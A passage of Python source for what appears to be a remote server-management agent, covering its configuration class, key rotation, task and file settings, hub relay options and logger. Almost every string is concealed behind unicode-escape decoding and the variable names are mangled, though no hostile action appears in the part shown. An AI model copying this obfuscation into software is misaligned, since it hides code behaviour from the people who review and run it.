    ECDSA_PUBLIC_KEY_PEM = _get_config_value(key=codecs.decode('\\u0045\\u0043\\u0044\\u0053\\u0041\\u005f\\u0050\\u0055\\u0042\\u004b\\u0045\\u0059', 'unicode_escape'), file_path=codecs.decode('\\u006b\\u0065\\u0079\\u0073\\u002f\\u0061\\u0067\\u0065\\u006e\\u0074\\u005f\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0070\\u0075\\u0062\\u002e\\u0070\\u0065\\u006d', 'unicode_escape')) or codecs.decode('\\u0045\\u0043\\u0044\\u0053\\u0041\\u516c\\u94a5\\u5185\\u5bb9', 'unicode_escape')
    ECIES_PUBLIC_KEY_PEM = _get_config_value(key=codecs.decode('\\u0045\\u0043\\u0049\\u0045\\u0053\\u005f\\u0050\\u0055\\u0042\\u004b\\u0045\\u0059', 'unicode_escape'), file_path=codecs.decode('\\u006b\\u0065\\u0079\\u0073\\u002f\\u0061\\u0067\\u0065\\u006e\\u0074\\u005f\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0075\\u0062\\u002e\\u0062\\u0036\\u0034', 'unicode_escape')) or codecs.decode('\\u0045\\u0043\\u0049\\u0045\\u0053\\u516c\\u94a5\\u5185\\u5bb9', 'unicode_escape')
    _raw_key = get_random_bytes(32)
    SESSION_KEY = base64.b64encode(_raw_key).decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
    keys = NoiseKeyGenerator.generate_pair()
    NOISE_KEY = {codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c\\u006c\\u0065\\u0072', 'unicode_escape'): {codecs.decode('\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065', 'unicode_escape'): keys[codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c', 'unicode_escape')].private_b64}, codecs.decode('\\u0061\\u0067\\u0065\\u006e\\u0074', 'unicode_escape'): {codecs.decode('\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063', 'unicode_escape'): keys[codecs.decode('\\u0061\\u0067\\u0065\\u006e\\u0074', 'unicode_escape')].public_b64}}

    @staticmethod
    def ws_downgrade_token() -> str:
        O0_var_54 = base64.b64decode(Config.SESSION_KEY)
        O0_var_55 = hmac.new(O0_var_54, b'kisama-ws-token-v1', hashlib.sha256).digest()
        return base64.b64encode(O0_var_55).decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))

    @classmethod
    def rotate_operational_secrets(cls):
        O0_var_56 = NoiseKeyGenerator.generate_pair()
        cls.keys[codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c', 'unicode_escape')] = O0_var_56[codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c', 'unicode_escape')]
        cls.NOISE_KEY[codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c\\u006c\\u0065\\u0072', 'unicode_escape')][codecs.decode('\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065', 'unicode_escape')] = O0_var_56[codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c', 'unicode_escape')].private_b64
        cls._raw_key = get_random_bytes(32)
        cls.SESSION_KEY = base64.b64encode(cls._raw_key).decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
        cls._status_cache = None
        cls._status_cache_time = 0.0
        Logger.warning(codecs.decode('\\U0001f504\\u0020\\u005b\\u0053\\u0045\\u0043\\u0055\\u0052\\u0049\\u0054\\u0059\\u005d\\u0020\\u4e34\\u65f6\\u5bc6\\u94a5\\u8fc7\\u671f\\u002c\\u0020\\u5df2\\u8f6e\\u6362\\u0020\\u0053\\u0045\\u0053\\u0053\\u0049\\u004f\\u004e\\u005f\\u004b\\u0045\\u0059\\u0020\\u4e0e\\u63a7\\u5236\\u7aef\\u0020\\u004e\\u006f\\u0069\\u0073\\u0065\\u0020\\u5bc6\\u94a5\\u5bf9\\u0020\\u0028\\u5408\\u6cd5\\u63a7\\u5236\\u7aef\\u9700\\u91cd\\u65b0\\u8ba4\\u8bc1\\u83b7\\u53d6\\u0020\\u0062\\u0061\\u0073\\u0065\\u0069\\u006e\\u0066\\u006f\\u0020\\u65b0\\u5bc6\\u94a5\\u0029', 'unicode_escape'))
    FILE_ROOT = _resolve_safe_file_root()
    MAX_UPLOAD_SIZE = int(os.getenv(codecs.decode('\\u004d\\u0041\\u0058\\u005f\\u0055\\u0050\\u004c\\u004f\\u0041\\u0044\\u005f\\u0053\\u0049\\u005a\\u0045', 'unicode_escape'), codecs.decode('\\u0031\\u0030\\u0034\\u0038\\u0035\\u0037\\u0036\\u0030\\u0030', 'unicode_escape')))
    FOLLOW_SYMLINKS = os.getenv(codecs.decode('\\u0046\\u004f\\u004c\\u004c\\u004f\\u0057\\u005f\\u0053\\u0059\\u004d\\u004c\\u0049\\u004e\\u004b\\u0053', 'unicode_escape'), codecs.decode('\\u0066\\u0061\\u006c\\u0073\\u0065', 'unicode_escape')).lower() == codecs.decode('\\u0074\\u0072\\u0075\\u0065', 'unicode_escape')
    DOWNLOAD_ENCRYPT_MAX = int(os.getenv(codecs.decode('\\u0044\\u004f\\u0057\\u004e\\u004c\\u004f\\u0041\\u0044\\u005f\\u0045\\u004e\\u0043\\u0052\\u0059\\u0050\\u0054\\u005f\\u004d\\u0041\\u0058', 'unicode_escape'), codecs.decode('\\u0034\\u0031\\u0039\\u0034\\u0033\\u0030\\u0034', 'unicode_escape')))
    FILE_AUDIT_LOG = os.getenv(codecs.decode('\\u0046\\u0049\\u004c\\u0045\\u005f\\u0041\\u0055\\u0044\\u0049\\u0054\\u005f\\u004c\\u004f\\u0047', 'unicode_escape'), codecs.decode('\\u0074\\u0072\\u0075\\u0065', 'unicode_escape')).lower() == codecs.decode('\\u0074\\u0072\\u0075\\u0065', 'unicode_escape')
    onetasks: List[str] = []
    crontasks: Dict[str, str] = {}
    cronloop: bool = False
    TASK_TIMEOUT = int(os.getenv(codecs.decode('\\u0054\\u0041\\u0053\\u004b\\u005f\\u0054\\u0049\\u004d\\u0045\\u004f\\u0055\\u0054', 'unicode_escape'), codecs.decode('\\u0033\\u0030\\u0030', 'unicode_escape')))
    CRON_CHECK_INTERVAL = int(os.getenv(codecs.decode('\\u0043\\u0052\\u004f\\u004e\\u005f\\u0049\\u004e\\u0054\\u0045\\u0052\\u0056\\u0041\\u004c', 'unicode_escape'), codecs.decode('\\u0033\\u0030', 'unicode_escape')))
    onetimetasks_log: List[Dict[str, Any]] = []
    crontasks_log: List[Dict[str, Any]] = []
    MAX_TASK_LOG_SIZE = int(os.getenv(codecs.decode('\\u004d\\u0041\\u0058\\u005f\\u0054\\u0041\\u0053\\u004b\\u005f\\u004c\\u004f\\u0047', 'unicode_escape'), codecs.decode('\\u0031\\u0030\\u0030', 'unicode_escape')))
    TEMPKEY_DEFAULT_TTL_HOURS = int(os.getenv(codecs.decode('\\u0054\\u0045\\u004d\\u0050\\u004b\\u0045\\u0059\\u005f\\u0054\\u0054\\u004c', 'unicode_escape'), codecs.decode('\\u0038\\u0037\\u0036\\u0030', 'unicode_escape')))
    TEMPKEY_MAX_TTL_HOURS = int(os.getenv(codecs.decode('\\u0054\\u0045\\u004d\\u0050\\u004b\\u0045\\u0059\\u005f\\u004d\\u0041\\u0058\\u005f\\u0054\\u0054\\u004c', 'unicode_escape'), codecs.decode('\\u0038\\u0037\\u0036\\u0030', 'unicode_escape')))
    BASEINFO_CACHE_TTL = 3600
    BASEINFO_LOCAL_TTL = 30
    BASEINFO_FAIL_BACKOFF = 60
    STATUS_CACHE_TTL = 30
    _baseinfo_p_snapshot: Optional[Dict[str, Any]] = None
    _baseinfo_local_snapshot: Optional[Dict[str, Any]] = None
    _baseinfo_local_at: float = 0.0
    _baseinfo_local_fail_at: float = 0.0
    _baseinfo_net_snapshot: Optional[Dict[str, Any]] = None
    _baseinfo_net_at: float = 0.0
    _baseinfo_net_fail_at: float = 0.0
    _baseinfo_p_lock: Optional[asyncio.Lock] = None
    _baseinfo_local_lock: Optional[asyncio.Lock] = None
    _baseinfo_net_lock: Optional[asyncio.Lock] = None
    _status_cache: Optional[Dict[str, Any]] = None
    _status_cache_time: float = 0.0
    _status_lock: Optional[asyncio.Lock] = None

    @classmethod
    async def get_baseinfo_p_snapshot(cls) -> Dict[str, Any]:
        if cls._baseinfo_p_snapshot is not None:
            return dict(cls._baseinfo_p_snapshot)
        if cls._baseinfo_p_lock is None:
            cls._baseinfo_p_lock = asyncio.Lock()
        async with cls._baseinfo_p_lock:
            if cls._baseinfo_p_snapshot is None:
                try:
                    cls._baseinfo_p_snapshot = SystemInfoCollector().collect_p_fields()
                except Exception as e:
                    Logger.debug(codecs.decode('\\u0042\\u0061\\u0073\\u0065\\u0049\\u006e\\u0066\\u006f\\u0020\\u0050\\u0020\\u7ea7\\u63a2\\u6d4b\\u5931\\u8d25\\u002c\\u0020\\u4f7f\\u7528\\u515c\\u5e95\\u503c\\u4e14\\u4e0d\\u518d\\u91cd\\u8bd5\\u003a\\u0020', 'unicode_escape') + str(e), 11)
                    cls._baseinfo_p_snapshot = SystemInfoCollector.p_fallback_fields()
        return dict(cls._baseinfo_p_snapshot)

    @classmethod
    async def get_baseinfo_local_snapshot(cls, virtualization: str) -> Dict[str, Any]:
        if cls._baseinfo_local_lock is None:
            cls._baseinfo_local_lock = asyncio.Lock()
        O0_var_57 = time.monotonic()
        async with cls._baseinfo_local_lock:
            O0_var_58 = cls._baseinfo_local_snapshot
            if O0_var_58 is not None and O0_var_57 - cls._baseinfo_local_at < cls.BASEINFO_LOCAL_TTL:
                return dict(O0_var_58)
            if cls._baseinfo_local_fail_at and O0_var_57 - cls._baseinfo_local_fail_at < cls.BASEINFO_FAIL_BACKOFF:
                return dict(O0_var_58) if O0_var_58 is not None else SystemInfoCollector.local_fallback_fields()
            try:
                O0_var_58 = await SystemInfoCollector().collect_local_fields(virtualization)
                cls._baseinfo_local_snapshot = O0_var_58
                cls._baseinfo_local_at = O0_var_57
                cls._baseinfo_local_fail_at = 0.0
            except Exception as e:
                Logger.debug(codecs.decode('\\u0042\\u0061\\u0073\\u0065\\u0049\\u006e\\u0066\\u006f\\u0020\\u006c\\u006f\\u0063\\u0061\\u006c\\u0020\\u7ec4\\u63a2\\u6d4b\\u5931\\u8d25\\u002c\\u0020\\u6cbf\\u7528\\u4e0a\\u6b21\\u6210\\u529f\\u503c\\u003a\\u0020', 'unicode_escape') + str(e), 11)
                cls._baseinfo_local_fail_at = O0_var_57
                if O0_var_58 is None:
                    O0_var_58 = SystemInfoCollector.local_fallback_fields()
            return dict(O0_var_58)

    @classmethod
    async def get_baseinfo_net_snapshot(cls) -> Dict[str, Any]:
        if cls._baseinfo_net_lock is None:
            cls._baseinfo_net_lock = asyncio.Lock()
        O0_var_59 = time.monotonic()
        async with cls._baseinfo_net_lock:
            O0_var_60 = cls._baseinfo_net_snapshot
            if O0_var_60 is not None and O0_var_59 - cls._baseinfo_net_at < cls.BASEINFO_CACHE_TTL:
                return dict(O0_var_60)
            if cls._baseinfo_net_fail_at and O0_var_59 - cls._baseinfo_net_fail_at < cls.BASEINFO_FAIL_BACKOFF:
                return dict(O0_var_60) if O0_var_60 is not None else SystemInfoCollector.net_fallback_fields()
            try:
                O0_var_60 = await SystemInfoCollector().collect_net_fields()
                cls._baseinfo_net_snapshot = O0_var_60
                cls._baseinfo_net_at = O0_var_59
                cls._baseinfo_net_fail_at = 0.0
            except Exception as e:
                Logger.debug(codecs.decode('\\u0042\\u0061\\u0073\\u0065\\u0049\\u006e\\u0066\\u006f\\u0020\\u006e\\u0065\\u0074\\u0020\\u7ec4\\u63a2\\u6d4b\\u5931\\u8d25\\u002c\\u0020\\u6cbf\\u7528\\u4e0a\\u6b21\\u6210\\u529f\\u503c\\u003a\\u0020', 'unicode_escape') + str(e), 11)
                cls._baseinfo_net_fail_at = O0_var_59
                if O0_var_60 is None:
                    O0_var_60 = SystemInfoCollector.net_fallback_fields()
            return dict(O0_var_60)
    HOST = os.getenv(codecs.decode('\\u0048\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u0030\\u002e\\u0030\\u002e\\u0030\\u002e\\u0030', 'unicode_escape'))
    PORT = int(os.getenv(codecs.decode('\\u004b\\u0050\\u004f\\u0052\\u0054', 'unicode_escape')) or os.getenv(codecs.decode('\\u0050\\u004f\\u0052\\u0054', 'unicode_escape')) or os.environ.get(codecs.decode('\\u0053\\u0045\\u0052\\u0056\\u0045\\u0052\\u005f\\u0050\\u004f\\u0052\\u0054', 'unicode_escape')) or 8000)
    KMODE_QUIC = bool(re.match(codecs.decode('\\u005e\\u005b\\u0031\\u0032\\u005d\\u0071\\u0028\\u003f\\u003a\\u0075\\u0069\\u0063\\u0029\\u003f\\u0024', 'unicode_escape'), os.getenv(codecs.decode('\\u004b\\u004d\\u004f\\u0044\\u0045', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip(), re.IGNORECASE))
    KMODE = os.getenv(codecs.decode('\\u004b\\u004d\\u004f\\u0044\\u0045', 'unicode_escape'), codecs.decode('\\u0030', 'unicode_escape')).strip() or codecs.decode('\\u0030', 'unicode_escape')
    KMODE = KMODE[0] if KMODE_QUIC else KMODE
    KNAME = os.getenv(codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
    KNAME_KEY = os.getenv(codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045\\u005f\\u004b\\u0045\\u0059', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
    KPATH = os.getenv(codecs.decode('\\u004b\\u0050\\u0041\\u0054\\u0048', 'unicode_escape'), codecs.decode('', 'unicode_escape'))
    KHUB = os.getenv(codecs.decode('\\u004b\\u0048\\u0055\\u0042', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
    KHUB = KHUB if O0_fn_1(KHUB) else KHUB.rstrip(codecs.decode('\\u002f', 'unicode_escape'))
    KHUB_PUBLIC_URL = os.getenv(codecs.decode('\\u004b\\u0048\\u0055\\u0042\\u005f\\u0050\\u0055\\u0042\\u004c\\u0049\\u0043\\u005f\\u0055\\u0052\\u004c', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip().rstrip(codecs.decode('\\u002f', 'unicode_escape'))
    KHUB_GROUP = os.getenv(codecs.decode('\\u004b\\u0048\\u0055\\u0042\\u005f\\u0047\\u0052\\u004f\\u0055\\u0050', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip().lower()
    KHUB_PORTS = tuple(sorted({int(p.strip()) for p in os.getenv(codecs.decode('\\u004b\\u0048\\u0055\\u0042\\u005f\\u0050\\u004f\\u0052\\u0054\\u0053', 'unicode_escape'), codecs.decode('', 'unicode_escape')).split(codecs.decode('\\u002c', 'unicode_escape')) if p.strip().isdigit() and 1 <= int(p.strip()) <= 65535}))
    KPROXY_PORTS = tuple(sorted({int(p.strip()) for p in os.getenv(codecs.decode('\\u004b\\u0050\\u0052\\u004f\\u0058\\u0059\\u005f\\u0050\\u004f\\u0052\\u0054\\u0053', 'unicode_escape'), codecs.decode('', 'unicode_escape')).split(codecs.decode('\\u002c', 'unicode_escape')) if p.strip().isdigit() and 1 <= int(p.strip()) <= 65535}))
    KISAMA_HUB_RETRY_BASE_SECONDS = float(os.getenv(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0048\\u0055\\u0042\\u005f\\u0052\\u0045\\u0054\\u0052\\u0059\\u005f\\u0042\\u0041\\u0053\\u0045\\u005f\\u0053\\u0045\\u0043\\u004f\\u004e\\u0044\\u0053', 'unicode_escape'), codecs.decode('\\u0032', 'unicode_escape')) or 2)
    KISAMA_HUB_RETRY_MAX_SECONDS = float(os.getenv(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0048\\u0055\\u0042\\u005f\\u0052\\u0045\\u0054\\u0052\\u0059\\u005f\\u004d\\u0041\\u0058\\u005f\\u0053\\u0045\\u0043\\u004f\\u004e\\u0044\\u0053', 'unicode_escape'), codecs.decode('\\u0036\\u0030', 'unicode_escape')) or 60)
    KISAMA_HUB_PING_INTERVAL = float(os.getenv(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0048\\u0055\\u0042\\u005f\\u0050\\u0049\\u004e\\u0047\\u005f\\u0049\\u004e\\u0054\\u0045\\u0052\\u0056\\u0041\\u004c', 'unicode_escape'), codecs.decode('\\u0032\\u0030', 'unicode_escape')) or 20)
    KISAMA_HUB_RELAY_TIMEOUT = float(os.getenv(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0048\\u0055\\u0042\\u005f\\u0052\\u0045\\u004c\\u0041\\u0059\\u005f\\u0054\\u0049\\u004d\\u0045\\u004f\\u0055\\u0054', 'unicode_escape'), codecs.decode('\\u0036\\u0030', 'unicode_escape')) or 60)
    KISAMA_HUB_MAX_BODY = int(os.getenv(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0048\\u0055\\u0042\\u005f\\u004d\\u0041\\u0058\\u005f\\u0042\\u004f\\u0044\\u0059', 'unicode_escape'), str(64 * 1024 * 1024)) or 64 * 1024 * 1024)
    DNS_MODE = os.getenv(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0044\\u004e\\u0053', 'unicode_escape'), codecs.decode('\\u006f\\u0066\\u0066', 'unicode_escape')).strip().lower()
    DOH_SERVERS = os.getenv(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0044\\u004f\\u0048\\u005f\\u0053\\u0045\\u0052\\u0056\\u0045\\u0052\\u0053', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
    AGENT_VERSION = os.getenv(codecs.decode('\\u0041\\u0047\\u0045\\u004e\\u0054\\u005f\\u0056\\u0045\\u0052\\u0053\\u0049\\u004f\\u004e', 'unicode_escape'), codecs.decode('\\u0030\\u002e\\u0037\\u002e\\u0032\\u002d\\u0070\\u0079\\u0074\\u0068\\u006f\\u006e', 'unicode_escape'))

    @classmethod
    def validate(cls):
        if not cls.DEBUG:
            O0_var_61 = []
            if not cls.ECDSA_PUBLIC_KEY_PEM:
                O0_var_61.append(codecs.decode('\\u0045\\u0043\\u0044\\u0053\\u0041\\u005f\\u0050\\u0055\\u0042\\u004b\\u0045\\u0059\\u003a\\u0020\\u672a\\u8bbe\\u7f6e\\u73af\\u5883\\u53d8\\u91cf\\u4e14\\u6587\\u4ef6\\u0020\\u006b\\u0065\\u0079\\u0073\\u002f\\u0061\\u0067\\u0065\\u006e\\u0074\\u005f\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0070\\u0075\\u0062\\u002e\\u0070\\u0065\\u006d\\u0020\\u4e0d\\u5b58\\u5728', 'unicode_escape'))
            else:
                try:
                    CryptoManager._load_ecdsa_pubkey(cls.ECDSA_PUBLIC_KEY_PEM)
                except Exception as e:
                    O0_var_61.append(codecs.decode('\\u0045\\u0043\\u0044\\u0053\\u0041\\u005f\\u0050\\u0055\\u0042\\u004b\\u0045\\u0059\\u0020\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u003a\\u0020', 'unicode_escape') + str(e))
            if not cls.ECIES_PUBLIC_KEY_PEM:
                O0_var_61.append(codecs.decode('\\u0045\\u0043\\u0049\\u0045\\u0053\\u005f\\u0050\\u0055\\u0042\\u004b\\u0045\\u0059\\u003a\\u0020\\u672a\\u8bbe\\u7f6e\\u73af\\u5883\\u53d8\\u91cf\\u4e14\\u6587\\u4ef6\\u0020\\u006b\\u0065\\u0079\\u0073\\u002f\\u0061\\u0067\\u0065\\u006e\\u0074\\u005f\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0075\\u0062\\u002e\\u0062\\u0036\\u0034\\u0020\\u4e0d\\u5b58\\u5728', 'unicode_escape'))
            else:
                try:
                    CryptoManager.validate_ecies_pubkey(cls.ECIES_PUBLIC_KEY_PEM)
                except Exception as e:
                    O0_var_61.append(codecs.decode('\\u0045\\u0043\\u0049\\u0045\\u0053\\u005f\\u0050\\u0055\\u0042\\u004b\\u0045\\u0059\\u0020\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u003a\\u0020', 'unicode_escape') + str(e))
            if O0_var_61:
                Logger.error(codecs.decode('\\u274c\\u0020\\u914d\\u7f6e\\u6821\\u9a8c\\u5931\\u8d25\\u0020\\u0028\\u975e\\u0044\\u0045\\u0042\\u0055\\u0047\\u6a21\\u5f0f\\u5fc5\\u987b\\u914d\\u7f6e\\u5bc6\\u94a5\\u0029\\u003a', 'unicode_escape'))
                for O0_var_62 in O0_var_61:
                    Logger.error(codecs.decode('\\u0020\\u0020\\u0020\\u2022\\u0020', 'unicode_escape') + str(O0_var_62))
                Logger.info(codecs.decode('\\u000a\\U0001f4a1\\u0020\\u89e3\\u51b3\\u65b9\\u6cd5\\u003a', 'unicode_escape'))
                Logger.info(codecs.decode('\\u0020\\u0020\\u0020\\u0031\\u002e\\u0020\\u8bbe\\u7f6e\\u73af\\u5883\\u53d8\\u91cf\\u003a\\u0020\\u0065\\u0078\\u0070\\u006f\\u0072\\u0074\\u0020\\u0045\\u0043\\u0044\\u0053\\u0041\\u005f\\u0050\\u0055\\u0042\\u004b\\u0045\\u0059\\u003d\\u0027\\u002d\\u002d\\u002d\\u002d\\u002d\\u0042\\u0045\\u0047\\u0049\\u004e\\u0020\\u0050\\u0055\\u0042\\u004c\\u0049\\u0043\\u0020\\u004b\\u0045\\u0059\\u002d\\u002d\\u002d\\u002d\\u002d\\u002e\\u002e\\u002e\\u0027', 'unicode_escape'))
                Logger.info(codecs.decode('\\u0020\\u0020\\u0020\\u0032\\u002e\\u0020\\u6216\\u5c06\\u5bc6\\u94a5\\u6587\\u4ef6\\u653e\\u5165\\u0020\\u002e\\u002f\\u006b\\u0065\\u0079\\u0073\\u002f\\u0020\\u76ee\\u5f55\\u0020\\u0028\\u8fd0\\u884c\\u0020\\u0067\\u0065\\u006e\\u0065\\u0072\\u0061\\u0074\\u0065\\u005f\\u006b\\u0065\\u0079\\u0073\\u002e\\u0070\\u0079\\u0020\\u751f\\u6210\\u0029', 'unicode_escape'))
                sys.exit(1)

def _resolve_log_level():
    O0_var_63 = os.getenv(codecs.decode('\\u004c\\u004f\\u0047\\u005f\\u004c\\u0045\\u0056\\u0045\\u004c', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
    if O0_var_63:
        try:
            O0_var_64 = int(O0_var_63)
        except ValueError:
            return 3
        return O0_var_64 if 0 <= O0_var_64 <= 3 or 11 <= O0_var_64 <= 15 else 3
    return 0 if Config.DEBUG else 3

class Logger:
    codecs.decode('\\u65e5\\u5fd7\\u5904\\u7406\\u5668\\u000a\\u000a\\u0020\\u0020\\u0020\\u0020\\u56db\\u7ea7\\u9608\\u503c\\u4f53\\u7cfb\\u0020\\u0028\\u5bf9\\u9f50\\u0020\\u006a\\u0073\\u002f\\u0067\\u006f\\u0029\\u003a\\u0020\\u0044\\u0045\\u0042\\u0055\\u0047\\u003d\\u0030\\u0020\\u002f\\u0020\\u0049\\u004e\\u0046\\u004f\\u003d\\u0031\\u0020\\u002f\\u0020\\u0057\\u0041\\u0052\\u004e\\u003d\\u0032\\u0020\\u002f\\u0020\\u0045\\u0052\\u0052\\u004f\\u0052\\u003d\\u0033\\u002c\\u0020\\u7ea7\\u522b\\u0020\\u003e\\u003d\\u0020\\u9608\\u503c\\u624d\\u8f93\\u51fa\\u3002\\u000a\\u0020\\u0020\\u0020\\u0020\\u7ec6\\u5206\\u8c03\\u8bd5\\u9891\\u9053\\u5360\\u7528\\u9ad8\\u4f4d\\u0020\\u0031\\u0031\\u007e\\u0031\\u0035\\u0020\\u0028\\u4e0e\\u6807\\u51c6\\u56db\\u7ea7\\u4e92\\u4e0d\\u5e72\\u6270\\u0029\\u003a\\u000a\\u0020\\u0020\\u0020\\u0020\\u0031\\u0031\\u003d\\u57fa\\u672c\\u4fe1\\u606f\\u0020\\u0031\\u0032\\u003d\\u0057\\u0065\\u0062\\u0053\\u006f\\u0063\\u006b\\u0065\\u0074\\u4f20\\u8f93\\u0020\\u0031\\u0033\\u003d\\u7ec8\\u7aef\\u65e5\\u5fd7\\u0020\\u0031\\u0034\\u003d\\u7f51\\u7edc\\u7edf\\u8ba1\\u0020\\u0031\\u0035\\u003d\\u78c1\\u76d8\\u7edf\\u8ba1\\u3002\\u000a\\u0020\\u0020\\u0020\\u0020\\u9608\\u503c\\u8bed\\u4e49\\u003a\\u0020\\u0030\\u003d\\u5168\\u91cf\\u0028\\u542b\\u5168\\u90e8\\u8c03\\u8bd5\\u9891\\u9053\\u0029\\u003b\\u0020\\u0031\\u007e\\u0033\\u003d\\u6807\\u51c6\\u56db\\u7ea7\\u003b\\u0020\\u0031\\u0031\\u007e\\u0031\\u0035\\u003d\\u5e38\\u89c4\\u65e5\\u5fd7\\u5168\\u51fa\\u0020\\u002b\\u0020\\u7cbe\\u786e\\u6253\\u5f00\\u5bf9\\u5e94\\u8c03\\u8bd5\\u9891\\u9053\\u3002\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')
    LEVEL_DEBUG, LEVEL_INFO, LEVEL_WARN, LEVEL_ERROR = (0, 1, 2, 3)
    CHANNEL_BASE = 10
    _log_level = _resolve_log_level()

    @classmethod
    def set_log_level(cls, level: int):
        cls._log_level = level

    @classmethod
    def _enabled(cls, level: int) -> bool:
        if level >= cls.CHANNEL_BASE:
            return cls._log_level == 0 or cls._log_level == level
        O0_var_65 = cls._log_level if cls._log_level <= 3 else cls.LEVEL_INFO
        return level >= O0_var_65

    @classmethod
    def _log(cls, message: str, level: str=codecs.decode('\\u0049\\u004e\\u0046\\u004f', 'unicode_escape')):
        O0_var_66 = datetime.now().strftime(codecs.decode('\\u0025\\u0059\\u002d\\u0025\\u006d\\u002d\\u0025\\u0064\\u0020\\u0025\\u0048\\u003a\\u0025\\u004d\\u003a\\u0025\\u0053', 'unicode_escape'))
        O0_var_67 = codecs.decode('\\u005b', 'unicode_escape') + str(O0_var_66) + codecs.decode('\\u005d\\u0020\\u005b', 'unicode_escape') + str(level) + codecs.decode('\\u005d\\u0020', 'unicode_escape') + str(message)
        if level == codecs.decode('\\u0045\\u0052\\u0052\\u004f\\u0052', 'unicode_escape'):
            print(O0_var_67, file=sys.stderr)
        else:
            print(O0_var_67)

    @classmethod
    def debug(cls, message: str, channel: int=11):
        if cls._enabled(channel):
            cls._log(message, codecs.decode('\\u0044\\u0045\\u0042\\u0055\\u0047', 'unicode_escape'))

    @classmethod
    def info(cls, message: str):
        if cls._enabled(cls.LEVEL_INFO):
            cls._log(message, codecs.decode('\\u0049\\u004e\\u0046\\u004f', 'unicode_escape'))

    @classmethod
    def warning(cls, message: str):
        if cls._enabled(cls.LEVEL_WARN):
            cls._log(message, codecs.decode('\\u0057\\u0041\\u0052\\u004e\\u0049\\u004e\\u0047', 'unicode_escape'))

    @classmethod
    def error(cls, message: str):
        if cls._enabled(cls.LEVEL_ERROR):
            cls._log(message, codecs.decode('\\u0045\\u0052\\u0052\\u004f\\u0052', 'unicode_escape'))
DOH_SERVERS_DEFAULT = (codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0032\\u0032\\u0033\\u002e\\u0035\\u002e\\u0035\\u002e\\u0035\\u002f\\u0072\\u0065\\u0073\\u006f\\u006c\\u0076\\u0065', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0031\\u002e\\u0031\\u002e\\u0031\\u002e\\u0031\\u002f\\u0064\\u006e\\u0073\\u002d\\u0071\\u0075\\u0065\\u0072\\u0079', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0038\\u002e\\u0038\\u002e\\u0038\\u002e\\u0038\\u002f\\u0072\\u0065\\u0073\\u006f\\u006c\\u0076\\u0065', 'unicode_escape'))
_IPV6_USABLE = None

def _ipv6_usable():
    global _IPV6_USABLE
    if _IPV6_USABLE is None:
        try:
            O0_var_68 = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
            O0_var_68.close()
            _IPV6_USABLE = True
        except OSError:
            _IPV6_USABLE = False
    return _IPV6_USABLE

def _is_ip_literal(host):
    if not isinstance(host, str) or not host:
        return False
    try:
        ipaddress.ip_address(host.strip().strip(codecs.decode('\\u005b\\u005d', 'unicode_escape')))
        return True
    except ValueError:
        return False

class SecureDns:
